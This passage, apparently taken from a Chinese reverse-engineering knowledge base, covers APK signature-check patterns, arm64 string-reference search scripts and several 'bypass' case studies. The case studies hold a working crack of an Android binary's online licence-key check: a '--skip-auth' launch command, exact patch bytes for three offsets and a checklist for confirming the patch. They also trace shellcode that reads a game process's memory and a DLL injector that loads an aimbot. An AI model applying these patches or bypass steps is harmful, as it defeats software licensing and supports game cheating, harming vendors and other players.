- 进程可能在 <100ms 内退出，shell 脚本的 `/proc/PID/mem` dump 来不及执行
- 用 `tcpdump` 抓取 C2 通信可获取密钥材料用于离线解密
- 注入工具的 gadget 库（`libgadget.so`）也包含 "gadget" 字符串，同样会被检测
- 详细的绕过策略实验记录和卡密保护模式见 `android-arm64-shellcode-analysis.md`

<!-- from apk-signature-verification.md -->
# APK 签名验证与完整性校验模式

## APK Signing Block (V2/V3) 检测

V2 签名位于 ZIP Central Directory 之前，格式：
```
┌─────────────────────────┐
│ size of block (8 bytes) │
├─────────────────────────┤
│ ID-value pairs          │
│  ├ size (8 bytes)       │
│  ├ ID (4 bytes)         │
│  └ data                 │
├─────────────────────────┤
│ size of block (8 bytes) │ ← 与头部相同
├─────────────────────────┤
│ magic: APK Sig Block    │
│ 42 65 67 69 6e 20 6f 66 │
│ 70 6b 20 53 69 67 ...   │
└─────────────────────────┘
```

V2 ID: `0x7109871a`
V3 ID: `0xf05368c0`

## 腾讯 GCloud SDK ChannelInfoUtil 模式

典型的游戏 SDK APK 渠道签名验证类，位于 `IIPS/Source/app/version_manager/signature/ChannelInfoUtil.cpp`。

### 关键函数

| 函数 | 用途 |
|------|------|
| `isV2Signature(path)` | 打开 APK → fseek 到 EOCD → 找 APK Signing Block offset → 检查是否有 V2 签名 |
| `isV2PlusOrV3Signature(path)` | 区分 V2 普通 vs V2+/V3（检查 signing block 中的 scheme ID） |
| `getV2SignBlockOffset(path)` | 返回 APK Signing Block 的文件偏移 |
| `getChannelInfoOffset(path)` | 读取渠道信息块偏移 |
| `writeChannleInfo(id, path, value)` | 通过 JNI 调用 Java 层写入渠道信息 |
| `reWriteV2ChannelInfo(old, new)` | 保留 V2 签名块，重写渠道信息到新 APK |

### 签名检测逻辑（Ghidra 反编译）

```c
// isV2Signature 核心逻辑
void isV2Signature(char *apkPath) {
    // 打开 APK 文件
    void *handle = open_apk(apkPath);  // FUN_001f4fb0
    if (!handle) return;
    
    // 读取签名块信息
    int result = read_sign_info(handle, &info);  // FUN_001f49d4
    close_apk(handle);
    
    if (result == 0 && info.offset != -1) {
        // 找到 V2/V3 签名块
        log("contains v2 or v3 signature");
        return 1;
    } else {
        // 仅 V1 签名
        log("contains v1 signature");
        return 0;
    }
}

// isV2PlusOrV3Signature 区分逻辑
void isV2PlusOrV3Signature(char *apkPath) {
    // ...
    if ((info.field1 & 0xfff) == 0 && (info.field2 & 0xfff) == 0) {
        // V2+ 或 V3 (对齐检查)
        return 1;
    } else {
        // 普通 V2
        log("contains common v2 signature, not V2+ or V3");
        return 0;
    }
}
```

### JNI 调用模式

`writeChannleInfo` 等函数通过 JNI 调用 Java 层实现：

```c
void writeChannleInfo(int id, char *path, char *value) {
    if (id < 0) return;
    if (!path || !value) return;
    
    JNIEnv *env;
    JavaVM *vm = getJavaVM();  // FUN_0026b83c
    if (!vm) return;
    
    vm->AttachCurrentThread(&env, NULL);
    
    jclass clazz = findClass("ChannelInfoUtil");
    jmethodID mid = env->GetStaticMethodID(clazz, "writeChannleInfo", "(ILjava/lang/String;Ljava/lang/String;)V");
    
    jstring jPath = env->NewStringUTF(path);
    env->CallStaticVoidMethod(clazz, mid, id, jPath, jValue);
    
    env->DeleteLocalRef(jPath);
    vm->DetachCurrentThread();
}
```

## 文件级完整性校验

### CRC32 + MD5 双重校验

腾讯 IFS (Installable File System) 模块使用 CRC32 + MD5 校验下载文件：

```
VERIFY_FILE_SECTOR_CRC_ERROR  ;[code]:%d    ← CRC32 校验失败
VERIFY_FILE_MD5_ERROR ;[code]:%d            ← MD5 校验失败
VERIFY_READ_ERROR ;[code]:%d                ← 读取错误
```

CRC32 通过 `libz.so` 的 `crc32()` 实现，在解压/读取流程中调用。

### 差分更新 MD5

`CheckLocalDiffMD5Flag` - 检查本地差分包的 MD5 标志。

## 搜索模式

在未知二进制中搜索 APK 签名验证相关代码：

```bash
# 字符串搜索
strings target.so | grep -iE 'v2.*sign|v3.*sign|channel.*info|apk.*sign|signing.*block'

# r2 搜索
r2 -q -c 'iz~signature' target.so
r2 -q -c 'iz~channel' target.so

# Python 搜索
python -c "
with open('target.so', 'rb') as f:
    data = f.read()
for kw in [b'isV2signature', b'v2 or v3', b'VERIFY_FILE', b'ChannelInfoUtil']:
    idx = data.find(kw)
    if idx != -1:
        print(f'{idx:#x}: {kw}')
"
```

<!-- from arm64-reverse-methodology.md -->
# arm64 无符号逆向方法论

> 在无符号（stripped）的 arm64 二进制中定位函数和数据的实用方法。适用于 IDA Pro 分析 .so/.dylib 等无符号库。
> 触发条件：目标二进制无符号表，需要通过字符串引用、调用模式定位关键函数。

---

## 1. arm64 字符串引用机制

arm64 使用 PC 相对寻址（ADRP+ADD 指令对）引用字符串，不像 x86 的绝对地址引用。

### 1.1 ADRP+ADD 原理

```asm
ADRP X0, #page@PAGE        ; 加载页地址（4KB 对齐）到 X0
ADD  X0, X0, #page@PAGEOFF ; 加页内偏移得到完整地址
```

- `ADRP` 取当前 PC 值，将低 12 位清零，加上 imm（以页为单位的偏移）
- `ADD` 加上页内偏移，得到最终的字符串地址
- 结果：一条字符串引用对应 **两条指令**

### 1.2 在 IDA 中识别

```asm
; 典型的字符串引用
ADRP    X1, #aTrustBuiltin@PAGE   ; 0xXXXXX
ADD     X1, X1, #aTrustBuiltin@PAGEOFF ; "TrustBuiltinRoots"
BL      sub_XXXXX                   ; 调用某函数
```

在 IDA 反汇编中，ADRP+ADD 通常紧跟在对字符串操作函数的调用之前（如 `strcmp`、`printf`、或内部函数）。

---

## 2. IDAPython ADRP 搜索脚本模板

当 IDA 的字符串交叉引用不可用时（如字符串在 .rodata 中但未被 IDA 识别为字符串），需要手动搜索。

### 2.1 搜索字符串并定位 ADRP 引用

```python
# ida_search_string_adrp.py
# 在 IDA Python Console 中运行
# 用法: 搜索包含指定关键词的字符串，定位所有 ADRP+ADD 引用
import idautils
import idc
import ida_bytes
import ida_search
import ida_idaapi

def search_string_references(keyword):
    """搜索字符串并定位所有引用点"""
    results = []
    
    # 第一步：在所有段中搜索字符串
    for seg in idautils.Segments():
        seg_start = idc.get_segm_start(seg)
        seg_end = idc.get_segm_end(seg)
        seg_name = idc.get_segm_name(seg)
        
        if '.rodata' not in seg_name and '.data' not in seg_name:
            continue
            
        ea = seg_start
        while ea < seg_end:
            s = idc.get_strlit_contents(ea)
            if s and keyword in s.decode('utf-8', errors='ignore'):
                str_addr = ea
                str_val = s.decode('utf-8', errors='ignore')
                print("[+] String found: '%s' at 0x%X" % (str_val, str_addr))
                
                # 第二步：查找交叉引用
                for xref in idautils.XrefsTo(str_addr):
                    caller_func = idc.get_func_name(xref.frm)
                    caller_addr = xref.frm
                    print("    [ref] 0x%X in %s" % (caller_addr, caller_func))
                    results.append({
                        'string': str_val,
                        'str_addr': str_addr,
                        'ref_addr': caller_addr,
                        'func': caller_func
                    })
                break
            ea = idc.next_head(ea, seg_end)
    
    if not results:
        print("[-] No results for '%s', trying binary search..." % keyword)
        # 降级：二进制搜索
        pattern = keyword.encode('utf-8')
        ea = ida_search.find_binary(0, ida_idaapi.BADADDR, 
                                      ' '.join('%02X' % b for b in pattern),
                                      16, ida_search.SEARCH_DOWN)
        while ea != ida_idaapi.BADADDR:
            print("[+] Binary match at 0x%X" % ea)
            for xref in idautils.XrefsTo(ea):
                print("    [ref] 0x%X in %s" % (xref.frm, idc.get_func_name(xref.frm)))
                results.append({
                    'string': keyword,
                    'str_addr': ea,
                    'ref_addr': xref.frm,
                    'func': idc.get_func_name(xref.frm)
                })
            ea = ida_search.find_binary(ea + 1, ida_idaapi.BADADDR,
                                          ' '.join('%02X' % b for b in pattern),
                                          16, ida_search.SEARCH_DOWN)
    
    print("\n[*] Total: %d references found" % len(results))
    return results

# 使用方法
results = search_string_references("TrustBuiltinRoots")
```

### 2.2 反向搜索：从函数找字符串

```python
# ida_func_strings.py
# 列出指定函数引用的所有字符串
import idautils
import idc

def get_func_strings(func_addr):
    """列出函数内引用的所有字符串"""
    func_end = idc.get_func_attr(func_addr, idc.FUNCATTR_END)
    if func_end == idc.BADADDR:
        print("[-] Invalid function address")
        return
    
    print("[*] Strings in function at 0x%X:" % func_addr)
    ea = func_addr
    while ea < func_end:
        # 检查是否是 ADRP 指令
        mnem = idc.print_insn_mnem(ea)
        if mnem == "ADRP":
            # 获取 ADRP 的目标地址
            op_val = idc.get_operand_value(ea, 1)
            # 检查下一条是否是 ADD
            next_ea = idc.next_head(ea, func_end)
            if idc.print_insn_mnem(next_ea) == "ADD":
                add_val = idc.get_operand_value(next_ea, 2)
                full_addr = op_val + add_val
                # 尝试读取字符串
                s = idc.get_strlit_contents(full_addr)
                if s:
                    print("  0x%X: \"%s\"" % (full_addr, s.decode('utf-8', errors='ignore')))
        ea = idc.next_head(ea, func_end)

# 使用方法
get_func_strings(0x8413F8)  # 替换为实际函数地址
```

---

## 3. 从字符串引用定位到函数的完整流程

```
1. 确认目标关键词（如 "TrustBuiltinRoots"、" certificate"、错误消息）
     ↓
2. 在 .rodata 段搜索字符串
     ├── 找到 → 获取字符串地址
     └── 未找到 → 二进制搜索（Search > Sequence of Bytes）
     ↓
3. 查找字符串的交叉引用（XrefsTo）
     ├── 有引用 → 跳到步骤 4
     └── 无引用 → IDA 可能未分析，手动搜索 ADRP 指令
         ↓
         遍历代码段，检查每条 ADRP 的目标页地址是否包含字符串
     ↓
4. 引用点所在的函数就是目标函数
     ├── F5 反编译
     ├── 分析参数和调用链
     └── 继续向上/向下追踪
```

### 3.1 手动 ADRP 搜索（最后手段）

当 IDA 的交叉引用完全不可用时：

```python
# ida_manual_adrp.py
# 手动搜索引用特定地址的 ADRP 指令
import idautils
import idc

def find_adrp_refs(target_addr):
    """搜索所有引用 target_addr 的 ADRP+ADD 指令对"""
    page_addr = target_addr & ~0xFFF  # 4KB 页对齐
    page_off = target_addr & 0xFFF
    
    print("[*] Searching for refs to 0x%X (page=0x%X, off=0x%X)" % 
          (target_addr, page_addr, page_off))
    
    results = []
    for seg in idautils.Segments():
        seg_name = idc.get_segm_name(seg)
        if '.text' not in seg_name:
            continue
        
        seg_start = idc.get_segm_start(seg)
        seg_end = idc.get_segm_end(seg)
        
        ea = seg_start
        while ea < seg_end:
            mnem = idc.print_insn_mnem(ea)
            if mnem == "ADRP":
                op_val = idc.get_operand_value(ea, 1)
                if op_val == page_addr:
                    next_ea = idc.next_head(ea, seg_end)
                    if idc.print_insn_mnem(next_ea) == "ADD":
                        add_val = idc.get_operand_value(next_ea, 2)
                        if add_val == page_off:
                            func = idc.get_func_name(ea)
                            print("[+] ADRP+ADD at 0x%X in %s" % (ea, func))
                            results.append(ea)
            ea = idc.next_head(ea, seg_end)
    
    print("[*] Found %d references" % len(results))
    return results

# 使用方法
find_adrp_refs(0x123456)  # 替换为目标字符串地址
```

---

## 4. arm64 调用约定速查

### 4.1 寄存器用途

| 寄存器 | 用途 | 保存者 |
|--------|------|--------|
| X0-X7 | 函数参数/返回值 | 调用者 |
| X8 | 间接结果地址（大返回值） | 调用者 |
| X9-X15 | 临时寄存器 | 调用者 |
| X16-X17 | IP0/IP1（PLT/链接器） | 调用者 |
| X18 | 平台保留 | — |
| X19-X28 | 被调用者保存 | 被调用者 |
| X29 (FP) | 帧指针 | 被调用者 |
| X30 (LR) | 返回地址 | 被调用者 |
| SP | 栈指针 | — |

### 4.2 函数调用识别

```asm
; 直接调用（短距离）
BL   target_function

; 间接调用（通过寄存器）
BLR  X0

; 尾调用（复用当前栈帧）
B    target_function
```

### 4.3 参数追踪技巧

在 Frida 中 Hook arm64 函数时：

```javascript
// arm64 函数参数对应
// arg1 = args[0] (X0)
// arg2 = args[1] (X1)
// ...
// 返回值 = retval (X0)

Interceptor.attach(targetAddr, {
    onEnter: function(args) {
        console.log("X0:", args[0]);
        console.log("X1:", args[1]);
        console.log("X2:", args[2]);
        // 读取指针指向的内存
        if (!args[0].isNull()) {
            console.log("  *X0:", args[0].readPointer());
        }
    },
    onLeave: function(retval) {
        console.log("Return value (X0):", retval);
    }
});
```

---

## 5. 与其他知识库的关系

- **字符串搜索脚本**：本文件的脚本模板可直接在 IDA Console 运行
- **Flutter SSL bypass**：ADRP 搜索是定位 `TrustBuiltinRoots` 的关键步骤，详见 `skill-android/references/flutter-ssl-bypass.md`
- **IDAPython 编码规范**：脚本编写前建议先读 `idapython-conventions.md`

<!-- from arm64-string-xref-search.md -->
# ARM64 ADRP+ADD 字符串引用搜索

当 r2 `axt` 或 IDA xref 找不到字符串引用时（常见于大文件或 stripped binary），手动搜索 ADRP+ADD 指令对。

## 原理

ARM64 访问远地址字符串的标准模式：
```
ADRP Xn, page_offset    ; 加载页基址 (4KB 对齐)
ADD  Xn, Xn, #page_off  ; 加页内偏移
```

## Python 搜索脚本

```python
import struct

def find_adrp_add_refs(data, target_addr, text_start=0xd01b0, text_end=None):
    """搜索 ADRP+ADD 引用到 target_addr 的指令地址"""
    if text_end is None:
        text_end = len(data)
    
    page = target_addr & ~0xfff
    page_offset = target_addr & 0xfff
    results = []
    
    for addr in range(text_start, text_end, 4):
        insn = struct.unpack_from('<I', data, addr)[0]
        
        # ADRP: 1xx10000 + imm
        if (insn & 0x9f000000) != 0x90000000:
            continue
        
        rd = insn & 0x1f
        immhi = (insn >> 5) & 0x7ffff
        immlo = (insn >> 29) & 0x3
        imm = (immhi << 2) | immlo
        if imm & 0x100000:
            imm -= 0x200000
        
        adrp_page = (addr & ~0xfff) + (imm << 12)
        if adrp_page != page:
            continue
        
        # 检查后续 1-5 条指令是否有 ADD Xn, Xn, #page_offset
        for delta in range(1, 6):
            next_addr = addr + delta * 4
            if next_addr >= text_end:
                break
            next_insn = struct.unpack_from('<I', data, next_addr)[0]
            # ADD imm12: 1001000100 + imm12 + Rn + Rd
            if (next_insn & 0xffc00000) != 0x91000000:
                continue
            add_rn = (next_insn >> 5) & 0x1f
            add_imm = (next_insn >> 10) & 0xfff
            if add_rn == rd and add_imm == page_offset:
                results.append(addr)
                break
    
    return results

# 使用示例
with open('target.so', 'rb') as f:
    data = f.read()

# 搜索引用到 0x7ef0e2 (/proc/self/maps) 的代码
refs = find_adrp_add_refs(data, 0x7ef0e2)
print(f'References: {[hex(r) for r in refs]}')
```

## Ghidra 替代方案

Ghidra headless 按名搜索更可靠（不受 rebasing 影响）：

```java
// 在 Ghidra Java 脚本中
FunctionManager fm = currentProgram.getFunctionManager();
Iterator<Function> funcs = fm.getFunctions(true);
while (funcs.hasNext()) {
    Function func = funcs.next();
    if (func.getName().contains("targetPattern")) {
        // 反编译此函数
    }
}
```

## 适用场景

- r2 `axt` 对 stripped binary 大文件找不到 xref
- Ghidra headless 地址偏移问题（image base 0x100000）
- 需要快速定位字符串引用而不想等全量分析

## 注意事项

- ADRP 范围 ±4GB（±1MB 页），超大二进制可能需要分段
- 部分编译器用 ADRP+LDR 替代 ADRP+ADD（通过 GOT 间接引用）
- `-O0` 编译的代码可能用 MOVZ+MOVK 替代 ADRP

<!-- from bypass-case-bt-kami.md -->
# 案例：Android ARM64 卡密验证绕过（宝塔内核 shell）

> 来源实战：`bt内核.sh` — 宝塔面板 Android 端内核组件，含在线卡密验证  
> 日期：2026-06-23  
> 工具链：radare2 + capstone + Python  
> 架构：ARM64 (AArch64), PIE, stripped, Android 28

---

## 一、目标特征

```
文件类型:  ELF 64-bit LSB pie executable, ARM aarch64
编译器:    Android NDK r23c (clang 21.0.0, +pgo +bolt +lto +mlgo)
链接:      动态链接, interpreter /system/bin/linker64
保护:      Stack Canary (canary=true), NX, PIE
strip:     是 (无符号)
文件大小:  ~19MB
```

**嵌入的 RSA 公钥**（RSA-1024，弱密钥）：
```
-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCgd+1OZfGD+V0MOZKGO45jmZsS
oUjr9c9GpJpkccYv9ARO9hf+IVPyIlkosKcrIFQ3rzKqq91mC9oNgkLm/jkGdj3M
Mk5Tu3aWfGQnpI9Zchjb46BaQHp7lttdJqD3Ea/2t7dKEmdZvA1rKnSZTJi4gT/p
fqhc1xXkqAU6ys06hwIDAQAB
-----END PUBLIC KEY-----
```

**验证服务器**: `https://w.t3yanzheng.com/`

---

## 二、关键函数与地址

| 地址 | 函数 | 作用 |
|------|------|------|
| `0xe59dec` | `fcn.00e59dec` | 主入口，菜单交互 + 调用认证 |
| `0xe5a2d8` | `fcn.00e5a2d8` | 在线认证流程（两次调用验证函数） |
| `0xeb0254` | `fcn.00eb0254` | **卡密验证核心**：HTTP 请求 + RSA 签名验证 |
| `0xe6d518` | `fcn.00e6d518` | 完整性校验（比对常量值） |
| `0xe713f8` | `fcn.00e713f8` | 结构体初始化（清零字段） |
| `0xe71474` | `fcn.00e71474` | 结果拷贝（src → dst，含 flag 字节） |
| `0xe71534` | `fcn.00e71534` | 结构体清理 |

**配置文件**: `/data/adb/dec_jumpout_offset.txt`（读取 hex offset，控制是否跳过验证）

---

## 三、验证流程分析

```
fcn.00e59dec (主入口)
  │
  ├─ 读取 /data/adb/dec_jumpout_offset.txt → bit 0 控制跳过
  │
  ├─ [0xe5a218] tbnz w8, #0, 0xe5a22c  ← 条件跳过
  │   └─ (不跳) → [0xe5a21c] bl fcn.00e5a2d8  ← 在线验证
  │       │
  │       ├─ [0xe5a634] bl fcn.00eb0254  ← 第 1 次卡密验证
  │       │   ├─ HTTP POST → https://w.t3yanzheng.com/
  │       │   ├─ RSA-1024 签名验证
  │       │   └─ 检查 JSON: token/expire/amount/sign
  │       │
  │       ├─ [0xe5a960] bl fcn.00eb0254  ← 第 2 次卡密验证
  │       │   └─ (同上)
  │       │
  │       └─ [0xe5a64c] ldrb w8, [sp, 0x120]  ← 读 flag
  │           └─ cbz w8 → 失败路径
  │
  ├─ [0xe5a220] cbz w0, 0xe5a22c  ← 检查返回值
  │   └─ (非0) → w0=1, 成功返回
  │
  └─ [0xe5a22c] → 跳过/失败后的公共路径
```

**关键发现**：`fcn.00eb0254` 被调用 2 次，每次的结果通过 `fcn.00e71474` 拷贝到 `sp+0x120`，最终检查 `[sp+0x120]` 的 flag 字节。

---

## 四-A、最简绕过：`--skip-auth` 启动参数

**这是最简单的绕过方式，无需任何二进制 patch。**

### 命令行参数解析流程

程序在 `0xe59f80` 开始解析 `argv`，循环比较每个参数：

```
0xe59fdc: ldr x28, [x23]           ; x28 = argv[i]
0xe59fe8: bl strcmp(x28, x19)      ; 比较参数 1
0xe59ff8: bl strcmp(x28, x20)      ; 比较参数 2
0xe5a008: bl strcmp(x28, x21)      ; 比较参数 3
0xe5a018: bl strcmp(x28, x22)      ; 比较参数 4
...
0xe5a048: adrp x1, 0xee000
0xe5a050: add  x1, x1, 0xacc       ; x1 = "--skip-auth"
0xe5a054: bl   strcmp(x28, "--skip-auth")
0xe5a058: cbz  w0, 0xe5a0fc        ; 匹配 → 跳转
```

### `--skip-auth` 匹配后的动作

```asm
; 0xe5a0fc:
mov w8, #1
str w8, [sp, 0xc]     ; 设置 skip_auth_flag = 1
b   0xe59fd0           ; 继续解析下一个参数
```

### flag 如何控制验证跳过

```asm
; 0xe5a120:
ldr w8, [sp, 0xc]      ; 读取 skip_auth_flag
; 0xe5a124:
tbz w8, #0, 0xe5a21c   ; 如果 flag=0 → 调用验证函数
; 如果 flag=1 → 跳过，直接到 0xe5a22c（成功路径）
b   0xe5a22c
```

### 使用方式

```bash
# 直接启动，跳过卡密验证
chmod +x bt内核.sh
./bt内核.sh --skip-auth

# 无需 patch 二进制，无需 root
```

### 完整参数表

通过逆向 `0xe59fe0-0xe5a0d0` 的 strcmp 链，识别出以下参数：

| 参数 | 比较地址 | 匹配后动作 |
|------|---------|-----------|
| `--skip-auth` | `0xeeacc` | `w8=1 → [sp+0xc]`（跳过验证） |
| 其他参数 | `x19/x20/x21/x22` 指向的字符串 | 设置 `w24`/`w25`/`w27` 标志位 |

### 为什么 --skip-auth 存在？

这很可能是**开发者调试后门**。在开发/测试阶段，开发者不想每次都走在线验证，所以预留了这个参数。发布时应该删除但忘了。

---

## 四-B、绕过方案演进（二进制 patch）

### ❌ v1/v2：直接 patch `fcn.00eb0254` 函数体

**思路**：替换整个验证函数为「初始化结构体 + 设置 flag = 1 + 返回 0」

```asm
; 补丁后的 fcn.00eb0254
stp x29, x30, [sp, #-0x10]!
mov x29, sp
mov x9, x8            ; 保存 x8
mov x0, x8            ; 传给 sub_E713F8
bl  sub_E713F8        ; 初始化结构体
mov w0, #1
strb w0, [x9]         ; flag = 1
mov w0, #0
ldp x29, x30, [sp], #0x10
ret
```

**结果**：Bus error → Segfault

### ❌ v3：修复 bl 编码

**发现**：bl 指令编码差 1 字节

| | 字节 | 目标 | 问题 |
|---|---|---|---|
| 错误 | `64 04 ff 97` | `0xe713f4` | 跳到指令中间 |
| 正确 | `65 04 ff 97` | `0xe713f8` | 正确函数入口 |

**修复后**：Segfault（仍崩溃）

### 🔍 根因分析：x8 不是结构体指针！

```asm
; 原始函数 fcn.00eb0254 开头
0xeb0278: mov x19, x8          ; x19 = 调用者的 x8 (保存)
0xeb027c: ldr x8, [x23, 0x28]  ; x8 = stack canary (覆盖!)
0xeb0280: mov x20, x0          ; x20 = arg1
0xeb0284: mov x0, x19          ; x0 = 原始 x8 → 传给 sub_E713F8
0xeb0294: bl  sub_E713F8
```

**真相**：`x8` 在调用者中被设置为 `sp + 0x10`（栈上 buffer 指针），但紧接着 `ldr x8, [x23, 0x28]` 将 x8 **覆盖为 stack canary**。

patch 假设 x8 是结构体指针，在函数入口处 `mov x9, x8` 保存的是原始 x8（`sp+0x10`）。`sub_E713F8` 接收的是 x19（=原始 x8），这部分正确。

**但 `strb w0, [x9]` 写入的地址取决于 x9 的值**。如果 x8 在调用时不是有效的结构体指针（或结构体布局不匹配），写入会崩溃。

### ✅ v4：Patch 调用者分支（最终方案）

**思路**：完全不动 `fcn.00eb0254`，改为 patch 调用者的条件跳转，永远跳过验证。

```python
# 补丁 1: 跳过第一个验证调用
#   0xe5a218: tbnz w8, #0, 0xe5a22c  →  b 0xe5a22c
addr1 = 0xe5a218
patch1 = bytes.fromhex('05000014')  # b +0x14 (5 instructions)

# 补丁 2: 跳过第二个验证调用
#   0xe5a920: tbz w0, #0, 0xe5a93c  →  b 0xe5a93c
addr2 = 0xe5a920
patch2 = bytes.fromhex('07000014')  # b +0x1c (7 instructions)

# 补丁 3: 完整性校验始终通过
#   0xe6d518: → mov w0, #1; ret
addr3 = 0xe6d518
patch3 = bytes.fromhex('20008052' 'c0035fd6')
```

**原理**：
- `tbnz w8, #0, target` → 如果 bit 0 = 1 则跳转（条件跳）
- `b target` → 无条件跳转（永远跳）
- 改为 `b` 后，验证函数**永远不会被调用**

---

## 五、关键教训

### 0. 先找启动参数，再找 patch 点

```
逆向优先级:
  1. 检查字符串表中的 "--xxx" / "--skip" / "--debug" / "--no-auth" 等参数
  2. 搜索 strcmp/strncmp 的调用集群（通常是参数解析器）
  3. 确认参数对应的 flag 存储位置和控制逻辑
  4. 如果存在 → 直接用参数绕过，零成本
  5. 如果不存在 → 再考虑二进制 patch
```

**本案中**：`--skip-auth` 参数完全绕过验证，但我们直到最后才发现。如果一开始就搜索 `rafind2 -s "skip" target`，能在 5 分钟内找到这个最简方案。

### 1. 不要假设寄存器用途

```
错误假设: x8 = 调用者传入的结构体指针
实际:     x8 被 ldr x8, [x23, 0x28] 覆盖为 stack canary
教训:     入口处 x8 的值 ≠ 函数内部 x8 的值
```

**正确做法**：追踪寄存器在整个函数中的生命周期，不要只看入口。

### 2. 条件分支 → 无条件分支是最安全的绕过

```
复杂度:  patch 函数体 > patch 分支跳转
风险:    patch 函数体需要理解完整调用约定
         patch 分支只需确认跳转目标正确
```

| 方案 | 需要理解 | 风险 | 可靠性 |
|------|---------|------|--------|
| patch 函数体 | 调用约定 + 结构体布局 + 子函数行为 | 高 | 低 |
| patch 条件分支 | 分支目标地址 | 低 | 高 |

### 3. Bus error → Segfault 的诊断路径

```
Bus error (SIGBUS)
  └─ 通常: 访问未对齐地址 / 跳到非指令边界
      └─ 检查: bl 编码是否正确？跳转目标是否在指令边界？

Segfault (SIGSEGV)
  └─ 通常: 写入只读内存 / 空指针 / 越界
      └─ 检查: 写入地址是否有效？寄存器值是否符合假设？
```

### 4. radare2 快速分析工作流

```bash
# 1. 字符串定位关键函数
rafind2 -s "token" target
rafind2 -s "auth" target
rafind2 -s "verify" target

# 2. xref 追踪
r2 -q -c 'aaa; axt @ str.xxx' target

# 3. 反汇编验证
r2 -q -c 'pd 30 @ addr' target

# 4. 直接 patch（用于快速验证）
r2 -q -c 's 0xADDR; wa b 0xTARGET; w -' target
```

### 5. ARM64 指令编码速查

```
b  target:    0x14 | (imm26 & 0x3FFFFFF)     # 无条件跳转
bl target:    0x94 | (imm26 & 0x3FFFFFF)     # 带链接跳转
cbz  w0, T:   0x34 | (imm19 << 5) | Rt       # 条件跳转
tbnz w8, #0, T: 0x37 | (imm14 << 5) | (b5<<31) | Rt
tbz  w0, #0, T:  0x36 | (imm14 << 5) | (b5<<31) | Rt
```

---

## 六、验证服务器交互

```
客户端 (bt内核)                    服务器 (w.t3yanzheng.com)
    │                                      │
    │  POST / (form-urlencoded)            │
    │  参数: token, imei, device_id, ...   │
    │  ──────────────────────────────►     │
    │                                      │
    │  ◄──────────────────────────────     │
    │  响应: JSON                          │
    │  { "status": 200,                    │
    │    "token": "...",                   │
    │    "expire": "...",                  │
    │    "amount": "...",                  │
    │    "sign": "RSA签名..." }            │
    │                                      │
    │  RSA-1024 公钥验证签名               │
    │  检查 HTTP 状态码 == 200             │
    │  逐字段验证 JSON 响应                │
```

---

## 七、补丁验证清单

补丁后验证步骤：

```bash
# 1. 文件完整性
file bt内核_patched_v4.sh    # 应仍为 ELF 64-bit ARM aarch64
md5sum bt内核_patched_v4.sh  # 确认只有补丁位置变化

# 2. 补丁位置验证
xxd -s 0xe5a218 -l 4 bt内核_patched_v4.sh   # 应为 05 00 00 14
xxd -s 0xe5a920 -l 4 bt内核_patched_v4.sh   # 应为 07 00 00 14
xxd -s 0xe6d518 -l 8 bt内核_patched_v4.sh   # 应为 20 00 80 52 c0 03 5f d6

# 3. radare2 反汇编确认
r2 -q -c 'pd 2 @ 0xe5a218' bt内核_patched_v4.sh  # 应为 b 0xe5a22c
r2 -q -c 'pd 2 @ 0xe5a920' bt内核_patched_v4.sh  # 应为 b 0xe5a93c
r2 -q -c 'pd 2 @ 0xe6d518' bt内核_patched_v4.sh  # 应为 mov w0, 1; ret

# 4. 在 Android 设备上运行
chmod +x bt内核_patched_v4.sh
./bt内核_patched_v4.sh
```

---

## 八、文件清单

| 文件 | 说明 |
|------|------|
| `bt内核.sh` | 原始文件 |
| `bt内核_patched_v4.sh` | 最终补丁版本 |
| `patch_kami_v4.py` | 补丁脚本（可复用） |

<!-- from bypass-case-cpu-render-shellcode.md -->
# 案例：Shellcode 加载型验证（cpu_render）

> 日期：2026-06-23
> 二进制：ARM64 ELF 16MB，同 t3yanzheng.com 验证体系

## 核心发现

字符串（`.t3card`、`https://w.t3yanzheng.com/`、`dec_jumpout_offset.txt`）存在于 .rodata，但 **ADRP+ADD 搜索结果为零** — 没有静态代码引用这些字符串。

## 原因

验证逻辑在运行时加载的 shellcode 中，不在主二进制。特征：
- `[dec-v2] dec_context ok shellcode=0x%llx` — shellcode 加载成功
- `[dec-v2] parse shellcode failed` — 加载失败
- `com.tencent.tmgp.dfm` + `/proc/%d/mem` — 读取游戏进程内存
- 大量游戏物品名（SCAR-H、AKM 等）— shellcode 数据

## 静态分析死胡同

| 尝试 | 结果 |
|------|------|
| ADRP+ADD 搜索关键字符串 | 0 hits |
| LDR literal 搜索 | 0 hits |
| 指针表搜索 | 0 hits |
| RELA relocation 搜索 | 0 hits |
| aaa + axt | 超时 |

## 结论

当静态 ADRP+ADD 分析对关键字符串完全失效时：
1. 检查是否有 `[dec-v2]`/`[dec-v3]` 前缀字符串 → shellcode 加载框架
2. 检查 `/proc/%d/mem` → 进程内存读写
3. 转 Frida 动态分析：hook `connect`/`sendto` 拦截验证请求

<!-- from bypass-case-gh-loader-aimbot.md -->
# 案例：GH_Loader DLL 注入器卡密绕过（Windows PE）

> 来源实战：网易云 future.exe + 驱动.exe，Windows PE32+ x86-64
> 日期：2026-07-07/08
> 工具链：radare2 + Python Capstone + Frida 17.x
> 架构：x86-64, PE32+, DLL injection, embedded HTTP server

---

## 一、目标特征

```
Loader:  PE32+ GUI, 64.8MB, 7 sections, .rsrc=64.5MB
DLL:     PE32+ DLL, 22.8MB (解密后), 11 sections, 字符串全部加密
保护:    自定义 XOR + AES-256, 节名随机化(.zL6, .=\i, .XFQ)
目标:    cloudmusic.exe (网易云音乐)
功能:    AI 自瞄辅助 (YOLOv8, D3D12 overlay, Makcu 硬件鼠标控制)
```

---

## 二、架构分析

### Loader (future.exe)

```
执行流程:
  1. 枚举 cloudmusic.exe 进程
  2. 从 .rsrc 提取 RCDATA/100 (21.77MB, XOR 加密 DLL)
  3. 从 .rsrc 提取 RCDATA/101 (42.61MB, 含 256.aes + 320.aes)
  4. 解密 DLL → 写入 C:\ProgramData\GH_Rec_AIMBOT\bi_log_wrapper.dll
  5. 创建共享内存 (GH_AIMBOT_ResourceDir 环境变量)
  6. CreateRemoteThread → LoadLibraryW 注入
  7. 清理 DLL 文件 (force-delete / reboot-delete)
```

### 资源结构

| 资源 | 大小 | 内容 |
|------|------|------|
| RCDATA/100 | 21.77MB | XOR 加密的 DLL |
| RCDATA/101 | 42.61MB | 归档文件 (256.aes 21.3MB + 320.aes 21.3MB) |

### RCDATA/101 归档格式

```
[num_entries: 4 bytes]
For each entry:
  [name_len: 2 bytes]
  [name: name_len bytes, ASCII]
